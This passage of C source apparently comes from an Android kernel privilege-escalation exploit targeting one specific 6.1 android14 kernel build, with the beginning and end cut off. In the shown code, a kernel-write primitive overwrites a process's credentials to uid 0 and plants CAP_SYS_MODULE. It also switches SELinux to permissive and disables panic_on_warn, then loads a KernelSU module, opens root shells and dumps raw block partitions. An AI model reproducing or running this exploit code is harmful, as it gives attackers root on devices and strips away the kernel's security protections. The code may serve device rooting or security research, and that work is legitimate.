    logf("[load] resolved %d / %d symbols from preresolved table\n", resolved, n_undef);

    int unresolved = 0;
    for (int i = 0; i < n_undef; i++) {
        if (!undefs[i].addr) {
            if (unresolved < 10)
                logf("[load] UNRESOLVED: %s\n", undefs[i].name);
            unresolved++;
        }
    }
    if (unresolved) {
        logf("[load] total unresolved: %d\n", unresolved);
        free(undefs);
        free(ko);
        return -1;
    }

    int patched = patch_ko_symbols(ko, undefs, n_undef);
    logf("[load] patched %d symbols\n", patched);
    free(undefs);
    if (patched != n_undef) {
        logf("[load] incomplete symbol patching; aborting\n");
        free(ko);
        return -1;
    }

    logf("[load] calling finit_module...\n");
    int memfd = (int)syscall(__NR_memfd_create, "ksu", 0U);
    if (memfd < 0) {
        logf("[load] memfd_create failed: %d\n", errno);
        logf("[load] falling back to init_module...\n");
        ret = (int)syscall(__NR_init_module, ko, (unsigned long)ko_len,
                           "allow_shell=1");
        logf("[load] init_module returned %d errno=%d\n", ret, errno);
        free(ko);
        return ret;
    }
    {
        size_t done = 0;
        while (done < ko_len) {
            ssize_t w = write(memfd, (char *)ko + done, ko_len - done);
            if (w <= 0) break;
            done += (size_t)w;
        }
        if (done != ko_len) {
            logf("[load] incomplete module copy: %zu/%zu bytes\n", done, ko_len);
            close(memfd);
            free(ko);
            return -1;
        }
    }
    free(ko);
    lseek(memfd, 0, SEEK_SET);
    /* M08 has CONFIG_MODULE_FORCE_LOAD=n.  Either IGNORE flag makes the
     * kernel reject this module with ENOEXEC before loading it.  The bundled
     * module has an allocated, empty __versions section, so the kernel's
     * normal version path is required here. */
    unsigned int module_flags = getenv("TIMER_CAPLOAD") ? 0 :
        (MODULE_INIT_IGNORE_MODVERSIONS | MODULE_INIT_IGNORE_VERMAGIC);
    ret = (int)syscall(__NR_finit_module, memfd, "allow_shell=1",
                       module_flags);
    logf("[load] finit_module returned %d errno=%d\n", ret, errno);
    close(memfd);
    return ret;
}

/* Shell su is unavailable until late-load on some Next UAPI 7 builds.  The
 * loader child still has uid 0 immediately after finit_module, so select the
 * already-validated Manager here, before it restores SELinux and exits. */
static int select_capload_manager(void)
{
    const char *value = getenv("TIMER_MANAGER_APPID");
    if (!value || !*value)
        return 0; /* Official KernelSU has no Next manager selection. */
    char *end = NULL;
    errno = 0;
    unsigned long target = strtoul(value, &end, 10);
    int parse_errno = errno;
    long real_uid = syscall(SYS_getuid);
    long effective_uid = syscall(SYS_geteuid);
    if (parse_errno || !end || *end || target < 10000 || target > 19999 ||
        real_uid != 0) {
        logf("[child] invalid Manager app ID or real uid=%ld euid=%ld\n",
             real_uid, effective_uid);
        return -1;
    }
    int fd = -1;
    syscall(SYS_reboot, KSU_INSTALL_MAGIC1, KSU_INSTALL_MAGIC2, 0, &fd);
    if (fd < 0) {
        logf("[child] Manager query fd unavailable\n");
        return -1;
    }
    uint32_t before = 0, after = 0;
    int rc = ioctl(fd, KSU_IOCTL_GET_MANAGER_APPID, &before);
    close(fd);
    if (rc != 0) {
        logf("[child] Manager app ID query failed errno=%d\n", errno);
        return -1;
    }
    if (before != target) {
        uintptr_t reply = 0;
        syscall(SYS_reboot, KSU_INSTALL_MAGIC1, KSU_CHANGE_MANAGER_UID,
                (unsigned int)target, &reply);
        if (reply != (uintptr_t)&reply) {
            logf("[child] Manager app ID switch not acknowledged\n");
            return -1;
        }
    }
    fd = -1;
    syscall(SYS_reboot, KSU_INSTALL_MAGIC1, KSU_INSTALL_MAGIC2, 0, &fd);
    if (fd < 0)
        return -1;
    rc = ioctl(fd, KSU_IOCTL_GET_MANAGER_APPID, &after);
    close(fd);
    logf("[child] MANAGER_APPID=%u PREVIOUS=%u\n", after, before);
    if (rc == 0 && after == target)
        g_selected_manager_appid = after;
    return rc == 0 && after == target ? 0 : -1;
}

/* --------------- end module loader --------------- */

static int wait_child_main(const char *mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    for (;;) {
        if (read(3, &ch, 1) != 1)
            _exit(131);
        if (!getenv("TIMER_CAPLOAD"))
            break;
        if (read(3, &g_slide, sizeof(g_slide)) != sizeof(g_slide))
            _exit(132);
        if (ch == 'R')
            _exit(restore_selinux_enforcing() == 0 ? 0 : 133);
        if (ch == 'C') {
            unsigned long long ce = read_cap_eff(getpid());
            logf("[child] self CapEff=%#llx\n", ce);
            if (write(4, &ce, sizeof(ce)) != sizeof(ce))
                _exit(134);
            continue;
        }
        logf("[child] received KASLR slide=%#llx\n", g_slide);
        break;
    }
    if (!strcmp(mode, "exitonly"))
        _exit(0);
    if (!strcmp(mode, "getuid"))
    {
        close(3);
        memset(&rep, 0, sizeof(rep));
        rep.magic = CHILD_MAGIC;
        rep.uid = (int)syscall(SYS_getuid);
        rep.euid = (int)syscall(SYS_geteuid);
        logf("[child] getuid mode: uid=%d euid=%d\n", rep.uid, rep.euid);
        (void)write(4, &rep, sizeof(rep));
        close(4);
        _exit(0);
    }
    if (!strcmp(mode, "iotest"))
    {
        close(3);
        logf("[iotest] start uid=%d euid=%d\n",
             (int)syscall(SYS_getuid), (int)syscall(SYS_geteuid));

        logf("[iotest] step1: open /proc/version\n");
        errno = 0;
        int fd1 = open("/proc/version", O_RDONLY);
        logf("[iotest] step1: fd=%d errno=%d\n", fd1, errno);
        if (fd1 >= 0) {
            char vbuf[128];
            ssize_t vr = read(fd1, vbuf, sizeof(vbuf) - 1);
            logf("[iotest] step1: read=%zd\n", vr);
            close(fd1);
        }

        logf("[iotest] step2: open /data/local/tmp/kernelsu.ko\n");
        errno = 0;
        int fd2 = open("/data/local/tmp/kernelsu.ko", O_RDONLY);
        logf("[iotest] step2: fd=%d errno=%d\n", fd2, errno);
        if (fd2 >= 0) {
            char rbuf[256];
            ssize_t rr = read(fd2, rbuf, sizeof(rbuf));
            logf("[iotest] step2: read=%zd errno=%d\n", rr, errno);
            close(fd2);
        }

        logf("[iotest] step3: malloc 500000\n");
        void *big = malloc(500000);
        logf("[iotest] step3: ptr=%p\n", big);
        if (big) {
            memset(big, 0x41, 500000);
            logf("[iotest] step3: memset done\n");
            free(big);
        }

        logf("[iotest] step4: open /proc/kallsyms\n");
        errno = 0;
        int fd3 = open("/proc/kallsyms", O_RDONLY);
        logf("[iotest] step4: fd=%d errno=%d\n", fd3, errno);
        if (fd3 >= 0) {
            char kbuf[256];
            ssize_t kr = read(fd3, kbuf, sizeof(kbuf) - 1);
            logf("[iotest] step4: read=%zd\n", kr);
            if (kr > 0) {
                kbuf[kr] = '\0';
                char *nl = strchr(kbuf, '\n');
                if (nl) *nl = '\0';
                logf("[iotest] first: %s\n", kbuf);
            }
            close(fd3);
        }

        logf("[iotest] step5: memfd_create\n");
        errno = 0;
        int mfd = (int)syscall(__NR_memfd_create, "test", 0U);
        logf("[iotest] step5: memfd=%d errno=%d\n", mfd, errno);
        if (mfd >= 0) close(mfd);

        logf("[iotest] ALL PASSED\n");
        memset(&rep, 0, sizeof(rep));
        rep.magic = CHILD_MAGIC;
        rep.uid = (int)syscall(SYS_getuid);
        rep.euid = (int)syscall(SYS_geteuid);
        (void)write(4, &rep, sizeof(rep));
        close(4);
        _exit(0);
    }
    if (!strcmp(mode, "load"))
    {
        close(3);
        if (fcntl(5, F_GETFD) >= 0) {
            dup2(5, STDOUT_FILENO);
            dup2(5, STDERR_FILENO);
        }
        logf("[child] load mode: loading KernelSU module directly\n");
        int lr;
        if (getenv("TIMER_CAPLOAD")) {
            (void)syscall(SYS_setfsuid, 0);
            (void)syscall(SYS_setfsgid, 0);
            unsigned long long ce = read_cap_eff(getpid());
            logf("[child] before module load CapEff=%#llx\n", ce);
            if (!(ce & (1ULL << 16))) {
                errno = EPERM;
                lr = -1;
            } else {
                lr = load_kernelsu();
            }
        } else {
            lr = load_kernelsu();
        }
        int load_errno = errno;
        if (lr == 0 && getenv("TIMER_CAPLOAD") &&
            select_capload_manager() != 0) {
            logf("[child] KernelSU loaded, but Manager selection failed\n");
            lr = -1;
        }
        if (getenv("TIMER_CAPLOAD"))
            (void)restore_selinux_enforcing();
        if (fcntl(5, F_GETFD) >= 0)
            fsync(5);
        memset(&rep, 0, sizeof(rep));
        rep.magic = CHILD_MAGIC;
        rep.uid = (int)syscall(SYS_getuid);
        rep.euid = (int)syscall(SYS_geteuid);
        rep.setuid_ret = lr;
        rep.setuid_errno = load_errno;
        rep.manager_appid = g_selected_manager_appid;
        logf("[child] load result=%d errno=%d\n", lr, load_errno);
        (void)write(4, &rep, sizeof(rep));
        close(4);
        _exit(lr == 0 ? 0 : 4);
    }
    close(3);

    if (!strcmp(mode, "ddimg"))
    {
        write(1, "[ddimg] ENTER\n", 14);
        /* quick diagnostic: exit immediately to test cred stability */
        if (getenv("TIMER_QUICK_EXIT")) {
            logf("[ddimg] QUICK_EXIT uid=%d euid=%d\n",
                 (int)syscall(SYS_getuid), (int)syscall(SYS_geteuid));
            _exit(42);
        }
        setbuf(stdout, NULL);
        int dlog = fcntl(5, F_GETFD) >= 0 ? 5 :
                   open("/data/local/tmp/.ddimg_log",
                        O_WRONLY | O_CREAT | O_TRUNC | O_SYNC, 0666);
#define DLOG(fmt, ...) do { \
    logf(fmt, ##__VA_ARGS__); \
    if (dlog >= 0) { \
        char _lb[512]; \
        int _ln = snprintf(_lb, sizeof(_lb), fmt, ##__VA_ARGS__); \
        if (_ln > 0) { \
            size_t _size = (size_t)_ln < sizeof(_lb) ? (size_t)_ln : sizeof(_lb) - 1; \
            write(dlog, _lb, _size); \
        } \
    } \
} while (0)
        DLOG("[ddimg] alive pid=%d fd4_ok=%d fd5_ok=%d\n", getpid(),
             fcntl(4, F_GETFD) >= 0 ? 1 : 0,
             fcntl(5, F_GETFD) >= 0 ? 1 : 0);
        if (dlog >= 0) fsync(dlog);
        DLOG("[ddimg] raw uid=%d euid=%d gid=%d egid=%d\n",
             (int)syscall(SYS_getuid), (int)syscall(SYS_geteuid),
             (int)syscall(SYS_getgid), (int)syscall(SYS_getegid));
        {
            char sebuf[256] = {0};
            int sef = open("/proc/self/attr/current", O_RDONLY);
            if (sef >= 0) { read(sef, sebuf, sizeof(sebuf)-1); close(sef); }
            DLOG("[ddimg] selinux context: %s\n", sebuf);
            char enfbuf[16] = {0};
            int enf = open("/sys/fs/selinux/enforce", O_RDONLY);
            if (enf >= 0) { read(enf, enfbuf, sizeof(enfbuf)-1); close(enf); }
            DLOG("[ddimg] enforce=%s\n", enfbuf);
        }
        {
            char capbuf[128] = {0};
            int capf = open("/proc/self/status", O_RDONLY);
            if (capf >= 0) {
                char sbuf[4096] = {0};
                read(capf, sbuf, sizeof(sbuf)-1);
                close(capf);
                char *p = strstr(sbuf, "CapEff:");
                if (p) {
                    char *nl = strchr(p, '\n');
                    if (nl) *nl = 0;
                    DLOG("[ddimg] %s\n", p);
                }
            }
        }
        DLOG("[ddimg] skipping setresuid (commit_creds BUG_ON real_cred!=cred)\n");
        DLOG("[ddimg] relying on FULLCAP + SID=kernel for block device access\n");
        if (dlog >= 0) fsync(dlog);
        char *ext = getenv("TIMER_EXTRACT");
        if (!ext || !ext[0]) {
            DLOG("[ddimg] TIMER_EXTRACT not set\n");
            if (dlog >= 0) close(dlog);
            _exit(10);
        }
        DLOG("[ddimg] TIMER_EXTRACT=%s\n", ext);
        char ebuf[4096];
        strncpy(ebuf, ext, sizeof(ebuf) - 1);
        ebuf[sizeof(ebuf) - 1] = 0;
        int ok = 0, fail = 0;
        char *pair = ebuf;
        while (pair && *pair) {
            char *next = strchr(pair, ',');
            if (next) *next++ = 0;
            char *colon = strchr(pair, ':');
            if (!colon) { pair = next; continue; }
            *colon = 0;
            const char *dev = pair;
            const char *out = colon + 1;
            DLOG("[ddimg] extracting %s -> %s\n", dev, out);
            errno = 0;
            int rfd = open(dev, O_RDONLY);
            DLOG("[ddimg] open(%s)=%d errno=%d\n", dev, rfd, errno);
            if (dlog >= 0) fsync(dlog);
            if (rfd < 0) { fail++; pair = next; continue; }
            unsigned long long blksz = 0;
            if (ioctl(rfd, BLKGETSIZE64, &blksz) < 0 || blksz == 0) {
                DLOG("[ddimg] invalid partition size errno=%d\n", errno);
                close(rfd);
                fail++;
                pair = next;
                continue;
            }
            DLOG("[ddimg] partition size=%llu bytes\n", blksz);
            errno = 0;
            int wfd = open(out, O_WRONLY | O_CREAT | O_TRUNC, 0644);
            DLOG("[ddimg] open(%s)=%d errno=%d\n", out, wfd, errno);
            if (wfd < 0) { close(rfd); fail++; pair = next; continue; }
            char iobuf[65536];
            unsigned long long done = 0;
            while (done < blksz) {
                unsigned long long left = blksz - done;
                size_t chunk = left > sizeof(iobuf) ? sizeof(iobuf) : (size_t)left;
                ssize_t nr = read(rfd, iobuf, chunk);
                if (nr <= 0) {
                    DLOG("[ddimg] read returned %zd errno=%d at offset %llu\n",
                         nr, errno, done);
                    break;
                }
                ssize_t nw = write(wfd, iobuf, nr);
                if (nw != nr) {
                    DLOG("[ddimg] short write %zd/%zd errno=%d\n", nw, nr, errno);
                    break;
                }
                done += nr;
                if ((done & 0xfffff) == 0)
                    DLOG("[ddimg] %s: %llu/%llu bytes\n", out, done, blksz);
            }
            int sync_result = fsync(wfd);
            close(rfd);
            close(wfd);
            DLOG("[ddimg] %s: %llu bytes written\n", out, done);
            if (done == blksz && sync_result == 0)
                ok++;
            else
                fail++;
            pair = next;
        }
        DLOG("[ddimg] done: %d ok, %d fail\n", ok, fail);
        if (dlog >= 0) fsync(dlog);
        memset(&rep, 0, sizeof(rep));
        rep.magic = CHILD_MAGIC;
        rep.uid = (int)syscall(SYS_getuid);
        rep.euid = (int)syscall(SYS_geteuid);
        rep.setuid_ret = fail == 0 ? 0 : -1;
        DLOG("[ddimg] writing report to fd4 (valid=%d) magic=%#x\n",
             fcntl(4, F_GETFD) >= 0 ? 1 : 0, rep.magic);
        ssize_t rep_w = write(4, &rep, sizeof(rep));
        DLOG("[ddimg] write(4) returned %zd errno=%d\n", rep_w, errno);
        close(4);
        if (dlog >= 0) { DLOG("[ddimg] exiting\n"); fsync(dlog); close(dlog); }
#undef DLOG
        _exit(fail == 0 ? 0 : 5);
    }

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);
    if (rep.uid != 0)
    {
        logf("[child] uid!=0, fixing via setresuid/setresgid (have FULLCAP)\n");
        errno = 0;
        long _sg = syscall(SYS_setresgid, 0, 0, 0);
        logf("[child] setresgid(0,0,0)=%ld errno=%d\n", _sg, errno);
        errno = 0;
        long _su = syscall(SYS_setresuid, 0, 0, 0);
        logf("[child] setresuid(0,0,0)=%ld errno=%d\n", _su, errno);
        if (_su != 0)
        {
            rep.setuid_ret = -1;
            (void)write(4, &rep, sizeof(rep));
            close(4);
            logf("[-] setresuid(0) failed; caps not effective\n");
            _exit(3);
        }
        rep.uid = 0;
        rep.euid = 0;
    }

    if (!strcmp(mode, "setuid"))
    {
        rep.setuid_ret = 0;
        rep.setuid_errno = 0;
        rep.ruid = (int)syscall(SYS_getuid);
        rep.reuid = (int)syscall(SYS_geteuid);
        rep.rsuid = (int)syscall(SYS_getuid);
        logf("[child] setuid mode done uid=%d euid=%d\n",
             rep.ruid, rep.reuid);
        (void)write(4, &rep, sizeof(rep));
        close(4);
        _exit(0);
    }

    if (!strcmp(mode, "fake"))
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        int st = 0;
        pid_t w;

        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[fake] child uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        w = fork();
        if (w == 0)
        {
            char *const av[] = {(char *)"sh",
                                (char *)"/data/local/tmp/ksu_stage.sh", NULL};

            if (fcntl(5, F_GETFD) >= 0) {
                dup2(5, STDOUT_FILENO);
                dup2(5, STDERR_FILENO);
            }
            execve("/system/bin/sh", av, envp);
            _exit(127);
        }
        if (w > 0)
            waitpid(w, &st, 0);
        logf("[fake] worker exit=%#x\n", st);
        if (fcntl(5, F_GETFD) >= 0) {
            dprintf(5, "[fake] worker exit=%#x\n", st);
            fsync(5);
        }
        _exit(0);
    }

    /*
     * Plant 1 zeroes uid+gid only; egid is still 2000.  If it stays that way
     * across execve(), cap_bprm's setgid downgrade intersects permitted with
     * the old (empty) set and the expanded bset never becomes effective.
     */
    errno = 0;
    {
        long sg = syscall(SYS_setresgid, 0, 0, 0);

        logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
    }
    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0)
    {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            char *cmd = getenv("TIMER_CMD");
            if (cmd && cmd[0])
            {
                char *const av[] = {(char *)"sh", (char *)"-c", cmd, NULL};
                execve("/system/bin/sh", av, envp);
            }
            else
            {
                char *const av[] = {(char *)"sh", (char *)"-i", NULL};
                execve("/system/bin/sh", av, envp);
            }
        }
        else if (!strcmp(mode, "extract_diag"))
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"echo '=== EXTRACT DIAG ==='; "
                                        "id; "
                                        "echo '--- selinux context ---'; "
                                        "cat /proc/self/attr/current 2>&1; echo; "
                                        "echo '--- getenforce ---'; "
                                        "getenforce 2>&1; "
                                        "echo '--- kptr_restrict ---'; "
                                        "cat /proc/sys/kernel/kptr_restrict 2>&1; "
                                        "echo '--- panic_on_warn ---'; "
                                        "cat /proc/sys/kernel/panic_on_warn 2>&1; "
                                        "echo '--- selinux kallsyms ---'; "
                                        "grep -i 'selinux_enforc\\|selinux_state\\|selinux_enabled\\|sel_read_enforce\\|enforcing_enabled\\|selinux_is_enabled' /proc/kallsyms 2>&1; "
                                        "echo '--- selinux_state bytes ---'; "
                                        "grep -w selinux_state /proc/kallsyms 2>&1; "
                                        "echo '--- try dd ---'; "
                                        "dd if=/dev/block/sdc60 of=/dev/null bs=512 count=1 2>&1; "
                                        "echo '--- avc_denied ---'; "
                                        "dmesg 2>/dev/null | grep -i 'avc.*denied' | tail -5; "
                                        "echo DIAG_DONE",
                                NULL};
            execve("/system/bin/sh", av, envp);
        }
        else if (!strcmp(mode, "probe"))
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; "
                                        "echo '--- iomem ---'; "
                                        "cat /proc/iomem 2>&1 | head -40; "
                                        "echo '--- kptr_restrict ---'; "
                                        "cat /proc/sys/kernel/kptr_restrict 2>&1; "
                                        "echo '--- kallsyms head ---'; "
                                        "head -5 /proc/kallsyms 2>&1; "
                                        "echo '--- kallsyms panic ---'; "
                                        "grep -w panic_on_warn /proc/kallsyms 2>&1; "
                                        "echo '--- selinux ---'; "
                                        "getenforce 2>&1; "
                                        "cat /proc/self/attr/current 2>&1; "
                                        "echo '--- panic_on_warn ---'; "
                                        "cat /proc/sys/kernel/panic_on_warn 2>&1; "
                                        "echo '--- vmallocinfo kernel ---'; "
                                        "cat /proc/vmallocinfo 2>&1 | grep -i 'vmall\\|text\\|rodata' | head -10; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

/* The fake payload writes fixed-width uid/euid pairs and a five-entry
 * capability block, so only the two cred layouts the profiles ship are safe
 * to synthesize. */
static int fake_layout_supported(void)
{
    if (CRED_UID_OFF == 4)
        return CRED_REQ == 0xb0 && CRED_ALLOC == 0xc0;
    if (CRED_UID_OFF == 8)
        return CRED_REQ == 0xb8 && CRED_ALLOC == 0xc0;
    return 0;
}

/* M08: keep task->cred == task->real_cred, and plant a pointer whose bit 16
 * grants CAP_SYS_MODULE in the real credential's cap_effective field. */
static int run_capload_chain(const char *release, unsigned long long cred_addr,
                             pid_t child, int go_fd, int st_fd,
                             unsigned char *raw)
{
    struct plant_res planted;
    unsigned long long cap_eff = 0;
    unsigned uid = ~0U, gid = ~0U;
    struct child_report rep;
    int got_report = 0, child_status = 0;

    if (strcmp(release,
               "6.1.157-android14-11-g14047afecd8b-ab16012876")) {
        logf("[-] capload is validated only for M08 build 16012876\n");
        goto fail;
    }
    /* DWARF from the matching vmlinux: cred.uid=0x4, cap_effective=0x38. */
    if (CRED_UID_OFF != 4 || CRED_REQ != 0xb0) {
        logf("[-] capload cred layout mismatch\n");
        goto fail;
    }

    if (stage_write(cred_addr + CRED_UID_OFF, 0, "uid_gid_slide", raw, NULL))
        goto fail;
    if (read_pid_real_ids(child, &uid, &gid) || uid != 0 || gid != 0) {
        logf("[-] capload uid/gid write not verified: %u/%u\n", uid, gid);
        goto fail;
    }
    if (!g_slide) {
        logf("[-] capload cannot resolve image slide\n");
        goto fail;
    }
    /* Both symbols are in writable image segments of this exact vmlinux.
     * A guessed physical-image base is unnecessary and can miss the target. */
    if (stage_write(SELINUX_STATE_STATIC + g_slide - 7, 0,
                    "selinux_permissive", raw, NULL))
        goto fail;
    if (read_selinux_enforce() != 0) {
        logf("[-] capload could not verify SELinux permissive\n");
        goto fail;
    }
    if (stage_write(PANIC_ON_WARN_STATIC + g_slide, 0,
                    "panic_on_warn", raw, NULL))
        goto fail;
    if (read_panic_on_warn() != 0) {
        logf("[-] capload could not verify panic_on_warn=0\n");
        goto fail;
    }

    /* The separate-parent node is not RB_EMPTY_NODE(), so it avoids the
     * WARN caused by the old self-parent payload. */
    for (int attempt = 1; attempt <= 6; attempt++) {
        unsigned long long parent_view, child_view = 0;
        unsigned char probe_msg[1 + sizeof(g_slide)] = {'C'};
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};

        memset(&planted, 0, sizeof(planted));
        if (stage_write(cred_addr + 0x38, 3, "cap_effective",
                        raw, &planted))
            goto fail;
        parent_view = read_cap_eff(child);
        memcpy(probe_msg + 1, &g_slide, sizeof(g_slide));
        if (write(go_fd, probe_msg, sizeof(probe_msg)) != sizeof(probe_msg) ||
            poll(&pf, 1, 10000) <= 0 ||
            read(st_fd, &child_view, sizeof(child_view)) != sizeof(child_view)) {
            logf("[-] capload child capability probe failed\n");
            goto fail;
        }
        cap_eff = child_view;
        logf("[capload] attempt=%d A=%#llx parent_CapEff=%#llx child_CapEff=%#llx\n",
             attempt, planted.A, parent_view, child_view);
        if (cap_eff & (1ULL << 16))
            break;
    }
    if (!(cap_eff & (1ULL << 16))) {
        logf("[-] capload did not obtain CAP_SYS_MODULE\n");
        goto fail;
    }

    logf("[capload] uid/gid=0, CAP_SYS_MODULE set, SELinux permissive; waking loader\n");
    {
        unsigned char go_msg[1 + sizeof(g_slide)] = {'A'};
        memcpy(go_msg + 1, &g_slide, sizeof(g_slide));
        if (write(go_fd, go_msg, sizeof(go_msg)) != sizeof(go_msg))
            goto fail;
    }
    close(go_fd);
    go_fd = -1;
    {
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        if (poll(&pf, 1, 30000) > 0 &&
            read(st_fd, &rep, sizeof(rep)) == sizeof(rep) &&
            rep.magic == CHILD_MAGIC)
            got_report = 1;
    }
    close(st_fd);
    st_fd = -1;
    if (waitpid(child, &child_status, 0) != child)
        child_status = -1;
    logf("[capload] report=%d load_ret=%d errno=%d child_status=%#x enforce=%d\n",
         got_report, got_report ? rep.setuid_ret : -999,
         got_report ? rep.setuid_errno : -999,
         child_status, read_selinux_enforce());
    if (got_report && rep.manager_appid)
        logf("MANAGER_APPID=%u\n", rep.manager_appid);
    return got_report && rep.setuid_ret == 0 &&
           WIFEXITED(child_status) && WEXITSTATUS(child_status) == 0 &&
           read_selinux_enforce() == 1 ? 0 : 1;

fail:
    if (go_fd >= 0 && read_selinux_enforce() == 0) {
        unsigned char restore_msg[1 + sizeof(g_slide)] = {'R'};
        memcpy(restore_msg + 1, &g_slide, sizeof(g_slide));
        if (write(go_fd, restore_msg, sizeof(restore_msg)) == sizeof(restore_msg)) {
            close(go_fd);
            close(st_fd);
            waitpid(child, NULL, 0);
            logf("[capload] abort restored enforce=%d\n",
                 read_selinux_enforce());
            return 1;
        }
    }
    if (go_fd >= 0)
        close(go_fd);
    if (st_fd >= 0)
        close(st_fd);
    kill(child, SIGKILL);
    waitpid(child, NULL, 0);
    return 1;
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0;
    char release[128] = {0};

    setvbuf(stdout, NULL, _IONBF, 0);
    /* A helper pipe can lose its reader when the system kills a target. */
    signal(SIGPIPE, SIG_IGN);

    g_kbuild = kbuild_current(release, sizeof(release));
    if (!g_kbuild)
    {
        logf("[-] unsupported kernel: %s\n",
             release[0] ? release : "(uname failed)");
        logf("[-] known builds:\n");
        kbuild_print_supported(stdout);
        return 1;
    }
    if (argc > 1 && !strcmp(argv[1], "build"))
    {
        logf("[+] running kernel: %s\n", release);
        kbuild_dump(g_kbuild, stdout);
        return 0;
    }
    if (argc == 4 && !strcmp(argv[1], "checkko")) {
        if (strcmp(release,
                   "6.1.157-android14-11-g14047afecd8b-ab16012876"))
            return 1;
        char *end = NULL;
        g_slide = strtoull(argv[3], &end, 0);
        if (!end || *end || !g_slide)
            return 1;
        size_t ko_len = 0;
        void *ko = read_file(argv[2], &ko_len);
        int ok = ko && validate_m08_prepatched_ko(ko, ko_len, 1) == 0;
        free(ko);
        logf("[checkko] %s for slide %#llx\n", ok ? "match" : "mismatch",
             g_slide);
        return ok ? 0 : 1;
    }
    logf("[+] build %s\n", release);

    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 ? argv[2] : "verify");

    if (argc > 1 && !strcmp(argv[1], "shell"))
    {
        shell_mode = 1;
        if (argc > 2)
            setenv("TIMER_CMD", argv[2], 1);
    }
    if (argc > 1 && !strcmp(argv[1], "probe"))
        shell_mode = 2;
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    if (argc > 1 && !strcmp(argv[1], "ids"))
        ids_only = 1;
    if (argc > 1 && !strcmp(argv[1], "fake"))
    {
        g_fake_stage = 1;
        if (argc > 2 && !strcmp(argv[2], "shell"))
        {
            shell_mode = 1;
            if (argc > 3)
                setenv("TIMER_CMD", argv[3], 1);
        }
    }
    if (argc > 1 && !strcmp(argv[1], "disarm"))
    {
        g_fake_stage = 1;
        g_disarm_only = 1;
        if (argc > 2 && !strcmp(argv[2], "selinux"))
            g_disarm_selinux = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "double"))
        g_double_test = 1;
    if (argc > 1 && !strcmp(argv[1], "noselinux"))
    {
        g_fake_stage = 1;
        g_noselinux = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "credonly"))
    {
        g_fake_stage = 1;
        g_noselinux = 1;
        g_credonly = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "setest"))
    {
        g_fake_stage = 1;
        g_exitonly = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "setuidtest"))
    {
        g_fake_stage = 1;
        g_exitonly = 2;
    }
    if (argc > 1 && !strcmp(argv[1], "getuidtest"))
    {
        g_fake_stage = 1;
        g_exitonly = 3;
    }
    if (argc > 1 && !strcmp(argv[1], "load"))
    {
        g_fake_stage = 1;
        g_exitonly = 4;
    }
    if (argc > 1 && !strcmp(argv[1], "capload"))
    {
        g_capload = 1;
        g_exitonly = 4;
        if (argc > 2) {
            char *end = NULL;
            errno = 0;
            unsigned long appid = strtoul(argv[2], &end, 10);
            if (errno || !end || *end || appid > 19999 ||
                (appid != 0 && appid < 10000)) {
                logf("[-] invalid capload Manager app ID\n");
                return 1;
            }
            g_capload_manager_appid = (unsigned int)appid;
        }
    }
    if (argc > 1 && !strcmp(argv[1], "ddimg"))
    {
        g_fake_stage = 1;
        g_ddimg = 1;
        if (argc > 2)
            setenv("TIMER_EXTRACT", argv[2], 1);
    }
    if (argc > 1 && !strcmp(argv[1], "extract"))
    {
        g_ddimg = 1;
        g_extract = 1;
        if (argc > 2)
            setenv("TIMER_EXTRACT", argv[2], 1);
    }
    if (argc > 1 && !strcmp(argv[1], "extract_diag"))
    {
        g_extract_diag = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "iotest"))
    {
        g_fake_stage = 1;
        g_exitonly = 5;
    }
    if (argc > 1 && !strcmp(argv[1], "seoff"))
        g_seoff_stage = 1;
    if (g_fake_stage && !fake_layout_supported())
    {
        logf("[-] fake cred layout not supported: uid=%#x cred=%#llx/%#llx\n",
             CRED_UID_OFF, CRED_REQ, CRED_ALLOC);
        return 1;
    }

    raw = malloc(48u << 20);
    if (!raw)
